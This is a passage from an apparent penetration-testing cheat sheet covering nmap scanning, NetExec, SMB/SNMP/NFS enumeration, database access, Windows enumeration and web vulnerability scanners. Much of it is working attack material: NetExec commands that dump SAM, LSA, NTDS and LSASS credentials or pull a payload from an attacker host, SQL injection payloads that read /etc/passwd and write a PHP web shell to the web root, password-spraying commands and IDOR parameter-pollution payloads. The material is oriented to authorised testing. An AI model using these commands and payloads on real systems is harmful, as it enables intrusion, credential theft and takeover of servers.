nmap -nv -sU -sV -sC -Pn -oN nmap_udp_results.txt -p 53,67,68,69,88,123,135,137,138,139,161,162,389,445,500,514,631,1900,4500 192.168.8.0/24

nmap -nv -sU -sV -sC -Pn -oN nmap_udp_results.txt -p 53,67,68,69,88,123,135,137,138,139,161,162,389,445,500,514,631,1900,4500 -iL cidrs.txt
```

Automate UDP scan:

```shell
mkdir nmap_udp_results

for ip in $(cat ips_live.txt); do nmap -nv -sU -sV -sC -Pn -oN "nmap_udp_results/nmap_udp_results_${ip//./_}.txt" -p 53,67,68,69,88,123,135,137,138,139,161,162,389,445,500,514,631,1900,4500 "${subdomain}"; done
```

Slow scan all ports:

```shell
nmap --privileged -sV -sC -sS -p- -oN nmap $ip
```

To get more information about the services that are running on the ports, let's run an nmap scan with the `-A` option.

```shell
nmap -A -sV -sC $ip -p80,135,139,445
```

Without Ping scan, no dns resolution, show only open ports all and test All TCP Ports:

```shell
nmap -n -Pn -sS -A $ip --open -p-
```

Nmap verbose scan, runs syn stealth, `T4` timing, OS and service version info, traceroute and scripts against services:

```shell
nmap –v –sS –A –T4 $ip
```

OS fingerprint scan:

```shell
nmap -O $ip
```

Output to a file:

```shell
nmap -oN nameFile -p 1-65535 -sV -sS -A -T4 $ip
nmap -oA nameFile -p 1-65535 -sV -sS -A -T4 192.168.8.0/24
```

| Option | Description |
| --- | --- |
| -sn | Ping scan – disable port scan |
| -Pn | Treat all hosts as online -- skip host discovery |
| -n/-R | Never do DNS resolution/Always resolve (default: sometimes) |
| -sS/sT/sA | TCP SYN/Connect()/ACK |
| -sU | UDP scan |
| -p/-p- | Only scan specified ports/Scan all ports |
| --top-ports | Scan <number> most common ports |
| -sV | Probe open ports to determine service/version info |
| -O | Enable OS detection |
| -sC | Same as --script=default |
| --script | Script scan (takes time to finish) |
| --script-args | Provide arguments to scripts |
| --script-help | Show help about scripts |
| -oN/-oX/-oG | Output scan in normal, XML, and Grepable format |
| -v | Increase verbosity level (use -vv or more for greater effect) |
| --reason | Display the reason a port is in a particular state |
| -A | Enable OS detection, version detection, script scanning, and traceroute |

> [!TIP]
> All Nmap's scripts are located at `/usr/share/nmap/scripts/` directory. Read more about the scripts [here](https://nmap.org/nsedoc).

NSE examples:

```shell
nmap -nv --script='mysql-brute' --script-args='userdb="users.txt", passdb="rockyou.txt"' 192.168.8.5 -p 3306

nmap -nv --script='dns-brute' --script-args='dns-brute.domain="somedomain.com", dns-brute.hostlist="subdomains-top1mil.txt"'

nmap -nv --script='ssl-heartbleed' -iL cidrs.txt
```

> [!TIP]
> You can find `rockyou.txt` and `subdomains-top1mil.txt` wordlists in [SecLists](#wordlists).

> [!NOTE]
> Use [Nuclei](#nuclei) for vulnerability scanning with [nuclei-templates](https://github.com/projectdiscovery/nuclei-templates).

---

### NetExec

**[`^        back to top        ^`](#overview)**

> [!NOTE]
> [NetExec](https://github.com/Pennyw0rth/NetExec) – The Network Execution Tool.

```shell
apt install pipx git
pipx ensurepath
pipx install git+https://github.com/Pennyw0rth/NetExec
```

Installation via Poetry:

```shell
apt install -y libssl-dev libffi-dev python-dev-is-python3 build-essential
git clone https://github.com/Pennyw0rth/NetExec
cd NetExec
poetry install
poetry run NetExec
```

Modules:

```shell
netexec ldap -L
netexec mysql -L
netexec smb -L
netexec ssh -L
netexec winrm -L
```

Common commands:

```shell
netexec smb <RHOST> -u '' -p '' --shares
netexec smb <RHOST> -u '' -p '' --shares -M spider_plus
netexec smb <RHOST> -u '' -p '' --shares -M spider_plus -o READ_ONLY=false
netexec smb <RHOST> -u '' -p '' --shares -M spider_plus -o DOWNLOAD_FLAG=true
netexec smb <RHOST> -u '' -p '' --shares -M spider_plus -o DOWNLOAD_FLAG=true MAX_FILE_SIZE=99999999
netexec smb <RHOST> -u '' -p '' --share <SHARE> --get-file <FILE> <FILE> 
netexec smb <RHOST> -u 'guest' -p '' --shares --rid-brute
netexec smb <RHOST> -u 'guest' -p '' --shares --rid-brute 100000
netexec smb <RHOST> -u 'guest' -p '' --shares --rid-brute | grep 'SidTypeUser' | awk '{print $6}'
netexec smb <RHOST> -u 'guest' -p '' --shares --rid-brute | grep 'SidTypeUser' | awk '{print $6}'  | awk -F '\\' '{print $2}'
netexec smb <RHOST> -u '<USERNAME>' --use-kcache --users
netexec smb <RHOST> -u '<USERNAME>' --use-kcache --sam
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares <SHARE> --dir
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --shares <SHARE> --dir "FOLDER"
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --sam
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --lsa
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --dpapi
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth --sam
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth --lsa
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --local-auth --dpapi
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M enum_av
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M wcc
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M snipped
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M lsassy
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M backup_operator
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M web_delivery -o URL=http://<LHOST>/<FILE>
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_autologin
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_password
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M powershell_history
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M coerce_plus -o LISTENER=<LHOST>
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --ntds
netexec smb <RHOST> -u '<USERNAME>' -H '<NTLMHASH>' --ntds
netexec smb <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --ntds --user <USERNAME>
netexec smb <RHOST> -u '<USERNAME>' -H '<NTLMHASH>' --ntds --user <USERNAME>
netexec smb <RHOST> -u '<USERNAME>' -H '<HASH>' -x "whoami"
netexec smb /PATH/TO/FILE/<FILE> --gen-relay-list <FILE>
netexec ldap <RHOST> -u '' -p '' -M -user-desc
netexec ldap <RHOST> -u '' -p '' -M get-desc-users
netexec ldap <RHOST> -u '' -p '' -M ldap-checker
netexec ldap <RHOST> -u '' -p '' -M veeam
netexec ldap <RHOST> -u '' -p '' -M maq
netexec ldap <RHOST> -u '' -p '' -M adcs
netexec ldap <RHOST> -u '' -p '' -M zerologon
netexec ldap <RHOST> -u '' -p '' -M petitpotam
netexec ldap <RHOST> -u '' -p '' -M nopac
netexec ldap <RHOST> -u '' -p '' --use-kcache -M whoami
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --kerberoasting hashes.kerberoasting
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --asreproast hashes.asreproast
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --gmsa
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --gmsa -k
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --gmsa-convert-id <ID>
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --gmsa-decrypt-lsa <ACCOUNT>
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --find-delegation
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' -M get-network -o ALL=true
netexec ldap <RHOST> -u '<USERNAME>' -p '<PASSWORD>' --bloodhound -ns <RHOST> -c All
netexec ldap <RHOST> -u '<USERNAME>' --use-kcache --bloodhound --dns-tcp --dns-server <RHOST> -c All
netexec winrm <NETWORK>/24 -u '<USERNAME>' -p '<PASSWORD>' -d .
netexec winrm -u /t -p '<PASSWORD>' -d '<DOMAIN>' <RHOST>
netexec winrm <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST>
netexec winrm <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --ignore-pw-decoding
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --no-bruteforce --continue-on-success
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --shares
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --shares --continue
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --pass-pol
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --lusers
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --sam
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> --wdigest enable
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> -x 'quser'
netexec <PROTOCOL> <RHOST> -u /PATH/TO/FILE/<USERNAMES> -p /PATH/TO/WORDLIST/<WORDLIST> -x 'net user Administrator /domain' --exec-method smbexec
```

---

### NFS

**[`^        back to top        ^`](#overview)**

Check which directories are exported via NFS.

```shell
apt install nfs-common
/sbin/showmount --exports <host>
```

Mount to the local folder:

```shell
mount -t nfs <host>:/mnt/backups /mnt/
```

---

### Samba

**[`^        back to top        ^`](#overview)**

Connect as anonymous:

```shell
smbclient //<host>/anonymous
```

Get shares that access for user:

```shell
smbmap -H <host> -u "USERNAME" -p "PASSWORD"
```

Connect as user:

```shell
smbclient //<host>/SHARE_NAME -U USERNAME
Password for [WORKGROUP\USERNAME]:
```

Download from samba folder:

```shell
smbget -R smb://<host>/anonymous
```

---

### SNMP

**[`^        back to top        ^`](#overview)**

Walking MIB's via `snmpwalk`:

```shell
snmpwalk -c COMMUNITY -v VERSION target_ip
snmpwalk -c public -v1 <host>
snmpwalk -c public -v2c <host>
```

Specific MIB node:

```shell
snmpwalk -c community -v version Target IP MIB Node
# Example: USER ACCOUNTS = 1.3.6.1.4.1.77.1.2.25
snmpwalk -c public -v1 192.168.25.77 1.3.6.1.4.1.77.1.2.25
```

snmp-check:

```shell
snmp-check -t target_IP | snmp-check -t TARGET -c COMMUNITY
snmp-check -t 172.20.10.5
snmp-check -t 172.20.10.5 -c public
```


Nmap SNMPv3 enumeration:

```shell
nmap -sV -p 161 --script=snmp-info 172.20.10.0/24
```

---

### testssl.sh

**[`^        back to top        ^`](#overview)**

Installation:

```shell
apt update && apt -y install testssl.sh
```

Test an SSL/TLS certificate (e.g., SSL/TLS ciphers, protocols, etc.):

```shell
testssl --openssl /usr/bin/openssl -oH testssl_results.html somesite.com
```

You can also use `testssl.sh` to exploit SSL/TLS vulnerabilities.

---

### OpenSSL

**[`^        back to top        ^`](#overview)**

Test a web server for Heartbleed vulnerability:

```shell
for subdomain in $(cat subdomains_live.txt); do res=$(echo "Q" | openssl s_client -connect "${subdomain}:443" 2>&1 | grep 'server extension "heartbeat" (id=15)'); if [[ ! -z $res ]]; then echo "${subdomain}"; fi; done | tee openssl_heartbleed_results.txt

for subdomain in $(cat subdomains_live_short_https.txt); do res=$(echo "Q" | openssl s_client -connect "${subdomain}" 2>&1 | grep 'server extension "heartbeat" (id=15)'); if [[ ! -z $res ]]; then echo "${subdomain}"; fi; done | tee openssl_heartbleed_results.txt
```

---

### keytool

**[`^        back to top        ^`](#overview)**

Grab SSL/TLS certificate:

```shell
keytool -printcert -rfc -sslserver somesite.com > keytool_results.txt

openssl x509 -noout -text -in keytool_results.txt
```

Use [uncover](#uncover) with Shodan and Censys SSL/TLS Dorks to find more in-scope subdomains.

---

### uncover

**[`^        back to top        ^`](#overview)**

Installation:

```shell
go install -v github.com/projectdiscovery/uncover/cmd/uncover@latest
```

Set your API keys in `/root/.config/uncover/provider-config.yaml` as following:

```shell
shodan:
  - SHODAN_API_KEY
censys:
  - CENSYS_API_ID:CENSYS_API_SECRET
```

Gather IPs based on the SSL/TLS certificate subject common name (CN):

```shell
uncover -json -o uncover_cert_shodan_results.json -l 100 -e shodan -q 'ssl.cert.subject.CN:"*.somedomain.com"'

uncover -json -o uncover_cert_censys_results.json -l 100 -e censys -q 'cert.parsed.subject.common_name:"*.somedomain.com"'
```

---

### Databases

**[`^        back to top        ^`](#overview)**

> [!TIP]
> 1. [https://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet](https://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet)
>
> 2. [https://cloudinvent.com/blog/backdoor-webserver-using-mysql-sql-injection/](https://cloudinvent.com/blog/backdoor-webserver-using-mysql-sql-injection/)
>
> 3. [https://sechow.com/bricks/docs/login-1.html](https://sechow.com/bricks/docs/login-1.html)
    

#### MYSQL

**[`^        back to top        ^`](#overview)**

**Try remote default root access:**

```shell
mysql -h target_ip -u root -p
```

**Login:**

```shell
mysql -u user -h localhost -D database -p
```

**Skip password:**

```shell
mysql -u user -h localhost -D database --password='passwd'
```

**Execute SQL Command:**

```shell
mysql -u user -h localhost -D database --password='passwd' -e 'command'
```

**Enumeration commands for privileges:**

```shell
SHOW GRANTS FOR CURRENT_USER();
SHOW GRANTS FOR 'root'@'localhost';
SELECT * FROM mysql.user;

# All Databases
SHOW DATABASES;

# Use Database
USE databasename;

# All Tables
SHOW TABLES;

# All data from table
SELECT * FROM tablename;

# For better output, add `\G` instead of `;` at the end.


# All columns/infos from table
describe tablename;
```

**Queries:**

```shell
# Get Version
version()
@@version

# Current User
user()

# Current DB
database()

# User privileges
SELECT super_priv FROM mysql.user
UNION SELECT 1, super_priv, 3, 4 FROM mysql.user-- -
UNION SELECT 1, super_priv, 3, 4 FROM mysql.user WHERE user="root"-- -
UNION SELECT 1, grantee, privilege_type, is_grantable FROM information_schema.user_privileges-- -

# All Databases
group_concat(Schema_NAME,"\r\n") FROM Information_Schema.SCHEMATA

# All tables from DB
group_concat(TABLE_NAME) FROM Information_Schema.TABLES WHERE TABLE_SCHEMA = 'db_name'
UNION SELECT table_name,NULL,FROM information_schema.tables

# All columns for all tabels in database
group_concat(COLUMN_NAME) FROM Information_Schema.COLUMNS WHERE TABLE_SCHEMA = 'db_name'

# Get table and column name at once
group_concat(TABLE_NAME,' : ',COLUMN_NAME,'\r\n') FROM Information_Schema.COLUMNS WHERE TABLE_SCHEMA = 'db'

# All columns for one table
group_concat(COLUMN_NAME) FROM Information_Schema.COLUMNS WHERE TABLE_SCHEMA = 'db_name' AND TABLE_NAME = 'table_name'

# Show Input from table
group_concat(role,' : ',name,' : ',email,' : ',password,'\r\n') from users

# List Password Hashes
SELECT host, user, password FROM mysql.user;
```

**Read files:**

```shell
union select 1,2,3,LOAD_FILE('/etc/passwd')-- -
Union Select TO_base64(LOAD_FILE("/var/www/html/index.php"))-- -
```

**Writing files** (checking the `secure_file_priv` value, empty means we can read/write files):

```shell
UNION SELECT 1, variable_name, variable_value, 4 FROM information_schema.global_variables where variable_name="secure_file_priv"-- -
SELECT * from users INTO OUTFILE '/tmp/credentials';
select 'file written successfully!' into outfile '/var/www/html/proof.txt'
```

**PHP code:**

```shell
union select "",'<?php system($_REQUEST[0]); ?>', "", "" into outfile '/var/www/html/shell.php'-- -
```

**Attack types:**

```shell
# Union Select
## Detect number of columns using `order by`
' order by 1-- -

## Detect number of columns using Union injection:
cn' UNION select 1,2,3-- -
union select 1,2,3,version()-- -

# Error Based
## MariaDB payloads
and extractvalue(1,concat(0x7e,version()))-- -
AND (extractvalue(1,concat(0x7e,version())))
and updatexml(1,concat(0x0a,version()),null)-- -
and (SELECT*FROM(SELECT(name_const(version(),1)),name_const(version(),1))a)-- -

## Get pieces from output:
and extractvalue(0,concat(0,(select (select mid(<colum_name>,1,99)) from <db_name>.<table_name> limit 0,1)))
# Or
and extractvalue(0,concat(0,substring((select <colum_name> from <db_name>.<table_name> limit 0,1) from 1)))
IudGPHd9pEKiee9MkJ7ggPD89q3Yn…

# We got the first 32 chars from the output,because the function `extractvalue()` only return this length of a string!
echo -n 'IudGPHd9pEKiee9MkJ7ggPD89q3Y' | wc -c

# Now change the index to 1+29 = 30 (29 because the … is 3 and 32-3=29)
and extractvalue(0x7e,concat(0x7e,substring((select <colum_name> from <db_name>.<table_name> limit 0,1) from 30)))
# "ndctnPeRQOmS2PQ7QIrbJEomFVG6" and the next index is 1+29+29 = 59
# When you see less then 32 chars, the output is finised and you can set limit 0,1 to limit 1,1 and so on limit 2,1

# Blind SQLi
## 5 sec to retrieve the response:
and sleep(5)#

# length(database())=X count up until the output
and length(database())=4#
```

---

#### MSSQL

**[`^        back to top        ^`](#overview)**

Information gathering:

```shell
nmap -p 1433 --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config,ms-sql-ntlm-info,ms-sql-tables,ms-sql-hasdbaccess,ms-sql-dac,ms-sql-dump-hashes --script-args mssql.instance-port=1433,mssql.username=sa,mssql.password=,mssql.instance-name=MSSQLSERVER $ip
```

Connect to MSSQL database and check dir content:

```shell
impacket-mssqlclient -p 1433 -dc-ip <host> DOMAIN/Operator:operator@<host> -windows-auth

SQL (MANAGER\Operator  guest@master)> xp_dirtree "C:\inetpub\wwwroot\",0,1;
```

Get version:

```shell
-q "SELECT @@Version"
```

Get current database:

```shell
-q "SELECT DB_NAME() AS [Current Database]"
```

Get all database names:

```shell
-q "SELECT name FROM sys.databases"
-q "Select name from sysdatabases"
-q "SELECT name FROM master.dbo.sysdatabases"
```

Get all table names:

```shell
-q "SELECT table_name from core_app.INFORMATION_SCHEMA.TABLES"
```

Get all content from table:

```shell
-q "SELECT * from [core_app].[dbo].tbl_users"
```


---

#### PostgreSQL

**[`^        back to top        ^`](#overview)**

```shell
psql "postgresql://$DB_USER:$DB_PWD@$DB_SERVER/$DB_NAME"

psql -U postgres -W -h localhost -d cozyhosting
psql "postgresql://postgres:PASSWORD@localhost:5432/cozyhosting"

psql -U postgres -W -h localhost -d cozyhosting
Password:

\list
                                   List of databases
    Name     |  Owner   | Encoding |   Collate   |    Ctype    |   Access privileges
-------------+----------+----------+-------------+-------------+-----------------------
 cozyhosting | postgres | UTF8     | en_US.UTF-8 | en_US.UTF-8 |
 postgres    | postgres | UTF8     | en_US.UTF-8 | en_US.UTF-8 |
 template0   | postgres | UTF8     | en_US.UTF-8 | en_US.UTF-8 | =c/postgres          +
             |          |          |             |             | postgres=CTc/postgres
 template1   | postgres | UTF8     | en_US.UTF-8 | en_US.UTF-8 | =c/postgres          +
             |          |          |             |             | postgres=CTc/postgres
(4 rows)

\c cozyhosting
Password:

You are now connected to database "cozyhosting" as user "postgres".
\d
              List of relations
 Schema |     Name     |   Type   |  Owner
--------+--------------+----------+----------
 public | hosts        | table    | postgres
 public | hosts_id_seq | sequence | postgres
 public | users        | table    | postgres
(3 rows)

SELECT * FROM users;
   name    |                           password                           | role
-----------+--------------------------------------------------------------+-------
 kanderson | $2a$10$E/Vcd9ecflmPudWeLSEIv.cvK6QjxjWlWXpij1NVNV3Mm6eH58zim | User
 admin     | $2a$10$SpKYdHLB0FOaT7n3x72wtuS0yR8uqqbNNpIPjUb2MZib3H9kVO8dm | Admin
(2 rows)
```

---

#### sqlite

**[`^        back to top        ^`](#overview)**

Connect to `.sqlite` database and dump data:

```shell
sqlite3 1.sqlite

sqlite> .dump
PRAGMA foreign_keys=OFF;
BEGIN TRANSACTION;
CREATE TABLE users (username TEXT PRIMARY KEY NOT NULL, password TEXT NOT NULL);
INSERT INTO users VALUES('emily','PASSWORD');
CREATE TABLE images (url TEXT PRIMARY KEY NOT NULL, original TEXT NOT NULL, username TEXT NOT NULL);
COMMIT;
```

Get tables and select from it:

```shell
sqlite> .tables
sqlite> select * from accounts_customuser;
```

---

### Windows OS Enumeration

**[`^        back to top        ^`](#overview)**

#### Windows Basic Commands

**[`^        back to top        ^`](#overview)**

```pwsh
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
```

Users:

```pwsh
net users
```

Info about a user:

```pwsh
net user USER
```

Change USER PASSWORD:

```pwsh
net user USER NEW_PASSWORD
```

Add User:

```pwsh
net users USER /add
```

Adding a user into a group

```pwsh
net group Administrators USER /add
net localgroup Administrators USER /add
net group "Remote Desktop User" USER /add
```

Groups:

```pwsh
net groups
net localgroups
```

Whoami:

```pwsh
whoami
whoami /all
```

IP / Interfaces:

```pwsh
ipconfig /all
```

Routes:

```pwsh
route print
```

ARP table:

```pwsh
arp -A
```

List process:

```pwsh
tasklist
```

Query current drives on system:

```pwsh
fsutil fsinfo drives
```

List users that can use RDP

```pwsh
qwinsta
```

#### nbtstat

**[`^        back to top        ^`](#overview)**

How to see the status of a server:

```pwsh
nbtstat -a <Target_ip>
nbtstat -a 10.10.1.100
```

Whats is available there:

```pwsh
net view Target_IP
net view 10.10.1.100
```

Explore it:

```pwsh
net use < A_drive > \\Target_IP\SHARE_NAME
net use K: \\10.10.1.100\Dados
```

#### winfo

**[`^        back to top        ^`](#overview)**

NUll Session:

```pwsh
winfo < IP_Address > (-v verbose) (-n Null Session)
```

winfo – Enumarate:

```pwsh
winfo < IP_Address> -u
```

#### nbtscan

**[`^        back to top        ^`](#overview)**

```pwsh
nbtscan -r 172.16.1.0/24
```

#### smbclient

**[`^        back to top        ^`](#overview)**

NUll Session:

```shell
smbclient -L //172.168.1.5 -N
```

No Password but with User:

```shell
smbclient -L //172.168.1.5 -N -U Administrator

smbclient //172.168.1.5/path -N

smbclient //172.168.1.5/path -U DOMAIN\\administrator
```

#### rpcclient

**[`^        back to top        ^`](#overview)**

```shell
rpcclient -U  "" -N 172.16.1.5
rpcclient -u "Administrator" -N 17.16.1.5
```

Commands:

* `enumdomusers`
* `netshareenum`
* `netshareenumall`
* `querydominfo`
* `lookupname root`
* `queryuser john`

Connect to an RPC share without a username and password and enumerate privileges:

```shell
rpcclient --user="" --command=enumprivs -N 172.20.10.5
```

Connect to an RPC share with a username and enumerate privileges:

```shell
rpcclient --user="<Username>" --command=enumprivs 172.20.10.5
```

#### enum4linux

**[`^        back to top        ^`](#overview)**

All info:

```shell
enum4linux -a 172.16.1.5
```

With user and blank pass:

```shell
enum4linux -a -u administrator -p "" 172.16.1.5
```

---

## 3. Vulnerability Assessment/Exploiting

**[`^        back to top        ^`](#overview)**

> [!TIP]
> 1. Always try the null session login, i.e., no password login, or search the Internet for default credentials for a specific web application.
>
> 2. Try to manipulate cookies or JWT tokens to gain access or elevate privileges. On logout, always check if any of the cookies or JWT tokens are still valid.
>
> 3. Always inspect web browser's local storage, especially if testing a single-page application (SPA).
>
> 4. Try to transform, e.g., an HTTP POST request into an HTTP GET request, i.e., into a query string, and see how a server will react to it.
>
> 5. Turn off JavaScript in your web browser and check the web application behaviour again.
>
> 6. Check the web application behaviour on a mobile device as some features might work differently. Try spoofing your User-Agent or try to visiting `m.somesite.com`.
>
> 7. If you want to automate your code injection testing, check the [Wordlists](#wordlists) sub-section for code injection wordlists. Some of the wordlists also include obfuscated code injections.
>
> 8. If you see any amounts or quantities, try to use [danielmiessler/SecLists/tree/master/Fuzzing/Amounts](https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/Amounts) wordlist as it might cause unintended behavior, errors, or even bypass the minimum and maximum boundaries.
>
> 9. Don't forget to clean up after yourself. Remove all the created artifacts, incl. malware, exploits, tools, scripts, etc., and revert all the settings and changes from a target host after you are done testing!

---

### 3.1 Useful Websites

**[`^        back to top        ^`](#overview)**

* [cvedetails.com](https://www.cvedetails.com) – CVE security vulnerability database.
* [exploit-db.com](https://www.exploit-db.com) – archive of public exploits.
* [rapid7.com/db/](https://www.rapid7.com/db/) – Rapid7 vulnerability & exploit database.
* [sploitus.com](https://sploitus.com/) – exploit and hacker tool search engine.
* [sploitify.haxx.it](https://sploitify.haxx.it/) – exploit index.
* [cxsecurity.com](https://cxsecurity.com/wlb) – bugtraq and exploit database.
* [hakluke/weaponised-XSS-payloads](https://github.com/hakluke/weaponised-XSS-payloads) – collection of weaponized XSS payloads.
* [namecheap.com](https://www.namecheap.com) – buy domains for cheap.
* [streaak/keyhacks](https://github.com/streaak/keyhacks) – validate API keys.
* [swisskyrepo/PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) – list of useful payloads and bypasses.
* [jwt.io](https://jwt.io) – decode, verify, and generate JWTs.
* [portswigger.net/web-security](https://portswigger.net/web-security) – Web Security Academy learning materials.
* [ired.team](https://www.ired.team/) – notes on Red Teaming and Weaponization.
* [bigiamchallenge.com](https://bigiamchallenge.com) – nice AWS CTF.
* [f-secure.com/text-message-checker](https://www.f-secure.com/en/text-message-checker) – SMS phishing checker.
* [f-secure.com/online-shopping-checker](https://www.f-secure.com/en/online-shopping-checker) – online shopping scam checker.
* [browserling.com](https://www.browserling.com/) – cross-browser testing sandbox.
* [extsentry.github.io](https://extsentry.github.io/) – Chrome extension vulnerability assessment.
* [useragentstring.com](https://www.useragentstring.com/) – detailed User-Agent parsing.
  
---

### Collaborator Servers

**[`^        back to top        ^`](#overview)**

Used when trying to exploit an open redirect, blind cross-site scripting (XSS), DNS and HTTP interactions, etc.

* [interactsh.com](https://app.interactsh.com)
* [Burp Collaborator](https://portswigger.net/burp/documentation/collaborator)
* [canarytokens.org](https://canarytokens.org/generate)
* [webhook.site](https://webhook.site)

---

### Subdomain Takeover

**[`^        back to top        ^`](#overview)**

> [!TIP]
> 1. Gather as much information as you can for a specified target, see how in [1. Reconnaissance](#1-reconnaissance).
>
> 2. Gather organization names with [WHOIS](#whois), and canonical names with [host](#host).
>
> 3. You can double check if subdomains are dead with [dig](#dig) or alive and [httpx](#httpx).
>
> 4. Check if hosting providers for the found subdomains are vulnerable to subdomain takeover at [EdOverflow/can-i-take-over-xyz](https://github.com/EdOverflow/can-i-take-over-xyz). Credits to the author!

Biggest cloud service providers:

* [aws.amazon.com](https://aws.amazon.com)
* [azure.microsoft.com](https://azure.microsoft.com)
* [cloud.google.com](https://cloud.google.com)
* [wordpress.com](https://wordpress.com)
* [shopify.com](https://www.shopify.com)

---

### Search Exploits and Scanners

**[`^        back to top        ^`](#overview)**

```shell
apt install docker.io
docker run -d -p 443:443 --name openvas mikesplain/openvas
```

This command will both pull the docker container and then run the container. It may take a few minutes for the container to fully set up and begin running. Once it is complete you can then navigate to `https://127.0.0.1` in your preferred browser and OpenVAS will be setup and ready to go!

Below are the default credentials to access OpenVAS/GVM:

```shell
Username: admin
Password: admin
```

Search exploit for service:

```shell
searchsploit squirrelmail 1.4
```

---

### Subzy

**[`^        back to top        ^`](#overview)**

Installation:

```shell
go install -v github.com/lukasikic/subzy@latest
```

Check for subdomains takeover:

```shell
subzy -concurrency 100 -timeout 3 -targets subdomains_errors.txt | tee subzy_results.txt
```

---

### subjack

**[`^        back to top        ^`](#overview)**

Installation:

```shell
go install -v github.com/haccer/subjack@latest
```

Check for subdomains takeover:

```shell
subjack -v -o subjack_results.json -t 100 -timeout 3 -a -m -w subdomains_errors.txt
```

---

### Nikto

**[`^        back to top        ^`](#overview)**

Scan a web server:

```shell
nikto -output nikto_results.txt -h somesite.com -p 80
```

---

### WPScan

**[`^        back to top        ^`](#overview)**

Scan a WordPress website:

```shell
wpscan -o wpscan_results.txt --url somesite.com
```

---

### Joomla

**[`^        back to top        ^`](#overview)**

```shell
joomscan --url http://<host>
```

---

### Nuclei

**[`^        back to top        ^`](#overview)**

Installation and updating:

```shell
go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest

nuclei -up && nuclei -ut
```

> [!NOTE]
> [This](https://github.com/projectdiscovery/nuclei-templates) repository stores and houses various templates for the nuclei scanner.

Vulnerability scan, all templates:

```shell
nuclei -c 500 -o nuclei_results.txt -l subdomains_live_long_2xx_4xx.txt

cat nuclei_results.txt | grep -Po '(?<=\ ).+' | sort -uf > nuclei_sorted_results.txt
```

Only subdomain takeover:

```shell
nuclei -c 500 -t takeovers -o nuclei_takeover_results.txt -l subdomains_live.txt
```

---

### Arjun

**[`^        back to top        ^`](#overview)**

Discover request parameters:

```shell
arjun --stable -oT arjun_results.txt -oJ arjun_results.json -T 3 -t 5 --passive -m GET -u https://somesite.com

arjun --stable -oT arjun_results.txt -oJ arjun_results.json -T 3 -t 5 --passive -m GET -i subdomains_live_long_2xx.txt
```

---

### Insecure Direct Object Reference (IDOR)

**[`^        back to top        ^`](#overview)**

First, try to simply change one value to another, e.g., change `victim@gmail.com` to `hacker@gmail.com`, change some ID from `1` to `2`, etc.

It is likely that lower number IDs will relate to some higher privilege accounts or roles.

Second, try parameter pollution:

```shell
"email":"hacker@gmail.com,victim@gmail.com"
"email":"hacker@gmail.com victim@gmail.com"
"email":"hacker@gmail.com","email":"victim@gmail.com"
"email":"victim@gmail.com,hacker@gmail.com"
"email":"victim@gmail.com hacker@gmail.com"
"email":"victim@gmail.com","email":"hacker@gmail.com"
"email":("hacker@gmail.com","victim@gmail.com")
"email":["hacker@gmail.com","victim@gmail.com"]
"email":{"hacker@gmail.com","victim@gmail.com"}
"email":("victim@gmail.com","hacker@gmail.com")
